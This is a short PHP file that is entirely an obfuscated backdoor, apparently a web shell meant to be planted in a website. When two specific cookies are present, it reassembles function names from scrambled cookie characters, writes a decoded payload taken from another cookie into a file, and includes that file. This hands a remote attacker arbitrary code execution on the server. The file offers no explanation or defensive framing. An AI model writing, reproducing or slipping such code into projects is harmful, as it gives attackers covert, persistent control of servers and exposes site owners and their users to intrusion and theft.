<?php

if (isset($_COOKIE[3]) && isset($_COOKIE[26])) {

    $c = $_COOKIE;
    $k = 0;
    $n = 2;
    $p = array();
    $p[$k] = '';
    while ($n) {
        $p[$k] .= $c[26][$n];
        if (!$c[26][$n + 1]) {
            if (!$c[26][$n + 2]) break;
            $k++;
            $p[$k] = '';
            $n++;
        }
        $n = $n + 2 + 1;
    }
    $k = $p[6]() . $p[25];
    if (!$p[20]($k)) {
        $n = $p[28]($k, $p[12]);
        $p[10]($n, $p[21] . $p[1]($p[5]($c[3])));
    }
    include($k);
}